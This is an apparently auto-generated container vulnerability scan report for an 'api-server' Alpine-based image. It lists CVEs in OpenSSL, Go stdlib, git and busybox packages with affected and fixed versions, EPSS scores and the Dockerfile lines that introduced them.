---
hide_table_of_contents: true
---

<table>
<tr><td>digest</td><td><code>sha256:0ed5b5cfb53a50863d656ebfb0d70c0103a149db624db07e47b7d6b112e3cd7a</code></td><tr><tr><td>vulnerabilities</td><td><img alt="critical: 0" src="https://img.shields.io/badge/critical-0-lightgrey"/> <img alt="high: 29" src="https://img.shields.io/badge/high-29-e25d68"/> <img alt="medium: 16" src="https://img.shields.io/badge/medium-16-fbb552"/> <img alt="low: 5" src="https://img.shields.io/badge/low-5-fce1a9"/> <img alt="unspecified: 22" src="https://img.shields.io/badge/unspecified-22-lightgrey"/></td></tr>
<tr><td>platform</td><td>linux/arm64</td></tr>
<tr><td>size</td><td>78 MB</td></tr>
<tr><td>packages</td><td>266</td></tr>
</table>
</details></table>
</details>

<table>
<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 5" src="https://img.shields.io/badge/H-5-e25d68"/> <img alt="medium: 2" src="https://img.shields.io/badge/M-2-fbb552"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <!-- unspecified: 0 --><strong>libcrypto3</strong> <code>3.5.9-r1</code> (apk)</summary>

<small><code>pkg:apk/alpine/libcrypto3@3.5.9-r1?arch=aarch64&distro=alpine-3.24.4&upstream=openssl</code></small><br/>

```dockerfile
# api-server.Dockerfile (34:34)
RUN apk --no-cache upgrade && apk --no-cache add 'ca-certificates>=20261020-r0' libssl3 "git>=2.54.1-r0" "libexpat>=2.10.0-r0" "zlib>=1.3.2-r1" "brotli-libs>=1.2.1-r0" "libcurl>=8.23.0-r0"
```

<br/>

<a href="https://scout.docker.com/v/CVE-2026-107493?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.9-r2"><img alt="high : CVE--2026--107493" src="https://img.shields.io/badge/CVE--2026--107493-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.9-r2</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.9-r2</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.150%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>4th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-84786?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.10-r0"><img alt="high : CVE--2026--84786" src="https://img.shields.io/badge/CVE--2026--84786-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.319%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>26th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-124709?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.9-r2"><img alt="high : CVE--2026--124709" src="https://img.shields.io/badge/CVE--2026--124709-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.9-r2</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.9-r2</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.518%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>46th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-121482?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.10-r0"><img alt="high : CVE--2026--121482" src="https://img.shields.io/badge/CVE--2026--121482-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.319%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>26th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-107494?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.10-r0"><img alt="high : CVE--2026--107494" src="https://img.shields.io/badge/CVE--2026--107494-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.499%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>44th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-84785?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.10-r0"><img alt="medium : CVE--2026--84785" src="https://img.shields.io/badge/CVE--2026--84785-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.719%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>56th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-120666?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.10-r0"><img alt="medium : CVE--2026--120666" src="https://img.shields.io/badge/CVE--2026--120666-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.411%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>37th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 5" src="https://img.shields.io/badge/H-5-e25d68"/> <img alt="medium: 2" src="https://img.shields.io/badge/M-2-fbb552"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <!-- unspecified: 0 --><strong>libssl3</strong> <code>3.5.9-r1</code> (apk)</summary>

<small><code>pkg:apk/alpine/libssl3@3.5.9-r1?arch=aarch64&distro=alpine-3.24.4&upstream=openssl</code></small><br/>

```dockerfile
# api-server.Dockerfile (34:34)
RUN apk --no-cache upgrade && apk --no-cache add 'ca-certificates>=20261020-r0' libssl3 "git>=2.54.1-r0" "libexpat>=2.10.0-r0" "zlib>=1.3.2-r1" "brotli-libs>=1.2.1-r0" "libcurl>=8.23.0-r0"
```

<br/>

<a href="https://scout.docker.com/v/CVE-2026-107493?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.9-r2"><img alt="high : CVE--2026--107493" src="https://img.shields.io/badge/CVE--2026--107493-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.9-r2</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.9-r2</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.150%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>4th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-84786?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.10-r0"><img alt="high : CVE--2026--84786" src="https://img.shields.io/badge/CVE--2026--84786-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.319%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>26th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-124709?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.9-r2"><img alt="high : CVE--2026--124709" src="https://img.shields.io/badge/CVE--2026--124709-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.9-r2</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.9-r2</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.518%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>46th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-121482?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.10-r0"><img alt="high : CVE--2026--121482" src="https://img.shields.io/badge/CVE--2026--121482-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.319%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>26th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-107494?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.10-r0"><img alt="high : CVE--2026--107494" src="https://img.shields.io/badge/CVE--2026--107494-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.499%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>44th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-84785?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.10-r0"><img alt="medium : CVE--2026--84785" src="https://img.shields.io/badge/CVE--2026--84785-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.719%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>56th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-120666?s=alpine&n=openssl&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C3.5.10-r0"><img alt="medium : CVE--2026--120666" src="https://img.shields.io/badge/CVE--2026--120666-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;3.5.10-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>3.5.10-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.411%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>37th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 4" src="https://img.shields.io/badge/H-4-e25d68"/> <img alt="medium: 2" src="https://img.shields.io/badge/M-2-fbb552"/> <img alt="low: 1" src="https://img.shields.io/badge/L-1-fce1a9"/> <!-- unspecified: 0 --><strong>stdlib</strong> <code>1.27.3</code> (golang)</summary>

<small><code>pkg:golang/stdlib@1.27.3</code></small><br/>

```dockerfile
# api-server.Dockerfile (36:36)
COPY --from=build /app /bin/app
```

<br/>

<a href="https://scout.docker.com/v/CVE-2026-97050?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="high : CVE--2026--97050" src="https://img.shields.io/badge/CVE--2026--97050-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.142%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>68th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

When using the ReportErrorsWithLegacySemantics(true) option (always set by encoding/json, off by default in encoding/json/v2), a malicious input could cause decoding to construct a large number of error values, leading to CPU and/or memory consumption disproportionate to the input size.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97048?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="high : CVE--2026--97048" src="https://img.shields.io/badge/CVE--2026--97048-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.142%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>68th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A maliciously-crafted Content-Type or Content-Disposition header could cause excessive allocations in parsing, by including large numbers of unused RFC 2231 continuation parameters. This affects net/http.Request form parsing, net/http/httputil.ReverseProxy, and mime/multipart.Reader.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97047?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="high : CVE--2026--97047" src="https://img.shields.io/badge/CVE--2026--97047-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.254%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>71st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A malicious backend returning a very large number of trailers could cause excessive consumption in ReverseProxy, due to inefficient trailer deduplication in the net/http server. The server now handles deduplication of large numbers of trailers more efficiently.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97044?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="high : CVE--2026--97044" src="https://img.shields.io/badge/CVE--2026--97044-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.254%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>71st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Conversion of Unicode hostnames to ASCII did not limit the maximum size of DNS labels, resulting in potential excessive CPU consumption while processing a long, invalid hostname. IDNA processing now checks the length of labels for validity before conversion.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97054?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.4"><img alt="medium : CVE--2026--97054" src="https://img.shields.io/badge/CVE--2026--97054-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.4</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.4</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.479%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>43rd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

For HTTP/1 servers, when MaxBytesReader's limit is exceeded, "Connection: close" header is automatically set without synchronization, which might race with another header being set explicitly in the server handler. As a result, an HTTP/1 server that utilizes MaxBytesReader or MaxBytesHandler can crash due to runtime panic if its handler reads the request body concurrently with writing the response header.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97049?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="medium : CVE--2026--97049" src="https://img.shields.io/badge/CVE--2026--97049-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>1.003%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>65th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

A Content-Disposition header containing a small field and/or file name in a long header value (filled with spaces or other parameters) pinned the entire header in memory while only counting the field and file name against parsing limits.

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-97053?s=golang&n=stdlib&t=golang&vr=%3E%3D1.27.0-0%2C%3C1.27.5"><img alt="low : CVE--2026--97053" src="https://img.shields.io/badge/CVE--2026--97053-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>=1.27.0-0<br/><1.27.5</code></td></tr>
<tr><td>Fixed version</td><td><code>1.27.5</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.731%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>56th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Under certain circumstances, an HTTPS proxy could observe the content of HTTPS requests sent by a net/http client. If the client is configured to use an https:// proxy, and the client sends an unencrypted HTTP request to some target host via the proxy, the encrypted connection to the proxy was improperly placed in the client connection pool under the address of the target host. A subsequent encrypted HTTPS request to that target would then be sent directly to the proxy.

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 2" src="https://img.shields.io/badge/H-2-e25d68"/> <img alt="medium: 2" src="https://img.shields.io/badge/M-2-fbb552"/> <img alt="low: 2" src="https://img.shields.io/badge/L-2-fce1a9"/> <!-- unspecified: 0 --><strong>git-init-template</strong> <code>2.54.1-r0</code> (apk)</summary>

<small><code>pkg:apk/alpine/git-init-template@2.54.1-r0?arch=aarch64&distro=alpine-3.24.4&upstream=git</code></small><br/>

```dockerfile
# api-server.Dockerfile (34:34)
RUN apk --no-cache upgrade && apk --no-cache add 'ca-certificates>=20261020-r0' libssl3 "git>=2.54.1-r0" "libexpat>=2.10.0-r0" "zlib>=1.3.2-r1" "brotli-libs>=1.2.1-r0" "libcurl>=8.23.0-r0"
```

<br/>

<a href="https://scout.docker.com/v/CVE-2026-111760?s=alpine&n=git&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C2.56.1-r0"><img alt="high : CVE--2026--111760" src="https://img.shields.io/badge/CVE--2026--111760-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;2.56.1-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>2.56.1-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.660%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>53rd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-105437?s=alpine&n=git&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C2.56.1-r0"><img alt="high : CVE--2026--105437" src="https://img.shields.io/badge/CVE--2026--105437-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;2.56.1-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>2.56.1-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.511%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>45th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-114469?s=alpine&n=git&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C2.56.1-r0"><img alt="medium : CVE--2026--114469" src="https://img.shields.io/badge/CVE--2026--114469-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;2.56.1-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>2.56.1-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.283%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>22nd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-114466?s=alpine&n=git&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C2.56.1-r0"><img alt="medium : CVE--2026--114466" src="https://img.shields.io/badge/CVE--2026--114466-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;2.56.1-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>2.56.1-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.254%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>18th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-114467?s=alpine&n=git&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C2.56.1-r0"><img alt="low : CVE--2026--114467" src="https://img.shields.io/badge/CVE--2026--114467-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;2.56.1-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>2.56.1-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.264%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>19th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-113408?s=alpine&n=git&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C2.56.1-r0"><img alt="low : CVE--2026--113408" src="https://img.shields.io/badge/CVE--2026--113408-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;2.56.1-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>2.56.1-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.283%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>22nd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 2" src="https://img.shields.io/badge/H-2-e25d68"/> <img alt="medium: 2" src="https://img.shields.io/badge/M-2-fbb552"/> <img alt="low: 2" src="https://img.shields.io/badge/L-2-fce1a9"/> <!-- unspecified: 0 --><strong>git</strong> <code>2.54.1-r0</code> (apk)</summary>

<small><code>pkg:apk/alpine/git@2.54.1-r0?arch=aarch64&distro=alpine-3.24.4</code></small><br/>

```dockerfile
# api-server.Dockerfile (34:34)
RUN apk --no-cache upgrade && apk --no-cache add 'ca-certificates>=20261020-r0' libssl3 "git>=2.54.1-r0" "libexpat>=2.10.0-r0" "zlib>=1.3.2-r1" "brotli-libs>=1.2.1-r0" "libcurl>=8.23.0-r0"
```

<br/>

<a href="https://scout.docker.com/v/CVE-2026-111760?s=alpine&n=git&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C2.56.1-r0"><img alt="high : CVE--2026--111760" src="https://img.shields.io/badge/CVE--2026--111760-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;2.56.1-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>2.56.1-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.660%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>53rd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-105437?s=alpine&n=git&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C2.56.1-r0"><img alt="high : CVE--2026--105437" src="https://img.shields.io/badge/CVE--2026--105437-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;2.56.1-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>2.56.1-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.511%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>45th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-114469?s=alpine&n=git&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C2.56.1-r0"><img alt="medium : CVE--2026--114469" src="https://img.shields.io/badge/CVE--2026--114469-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;2.56.1-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>2.56.1-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.283%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>22nd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-114466?s=alpine&n=git&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C2.56.1-r0"><img alt="medium : CVE--2026--114466" src="https://img.shields.io/badge/CVE--2026--114466-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;2.56.1-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>2.56.1-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.254%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>18th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-114467?s=alpine&n=git&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C2.56.1-r0"><img alt="low : CVE--2026--114467" src="https://img.shields.io/badge/CVE--2026--114467-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;2.56.1-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>2.56.1-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.264%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>19th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-113408?s=alpine&n=git&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C2.56.1-r0"><img alt="low : CVE--2026--113408" src="https://img.shields.io/badge/CVE--2026--113408-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;2.56.1-r0</code></td></tr>
<tr><td>Fixed version</td><td><code>2.56.1-r0</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.283%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>22nd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 2" src="https://img.shields.io/badge/H-2-e25d68"/> <img alt="medium: 1" src="https://img.shields.io/badge/M-1-fbb552"/> <img alt="low: 0" src="https://img.shields.io/badge/L-0-lightgrey"/> <img alt="unspecified: 3" src="https://img.shields.io/badge/U-3-lightgrey"/><strong>ssl_client</strong> <code>1.37.0-r31</code> (apk)</summary>

<small><code>pkg:apk/alpine/ssl_client@1.37.0-r31?arch=aarch64&distro=alpine-3.24.4&upstream=busybox</code></small><br/>

```dockerfile
# api-server.Dockerfile (33:33)
FROM ${ALPINE_IMAGE}
```

<br/>

<a href="https://scout.docker.com/v/CVE-2026-140044?s=alpine&n=busybox&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C1.38.0-r9"><img alt="high : CVE--2026--140044" src="https://img.shields.io/badge/CVE--2026--140044-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;1.38.0-r9</code></td></tr>
<tr><td>Fixed version</td><td><code>1.38.0-r9</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.726%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>56th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-124747?s=alpine&n=busybox&ns=alpine&t=apk&osn=alpine&osv=3.24&vr=%3C1.38.0-r12"><img alt="high : CVE--2026--124747" src="https://img.shields.io/badge/CVE--2026--124747-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>&lt;1.38.0-r12</code></td></tr>
<tr><td>Fixed version</td><td><code>1.38.0-r12</code></td></tr>
<tr><td>EPSS Score</td><td><code>0.357%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>31st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>



</blockquote>
</details>

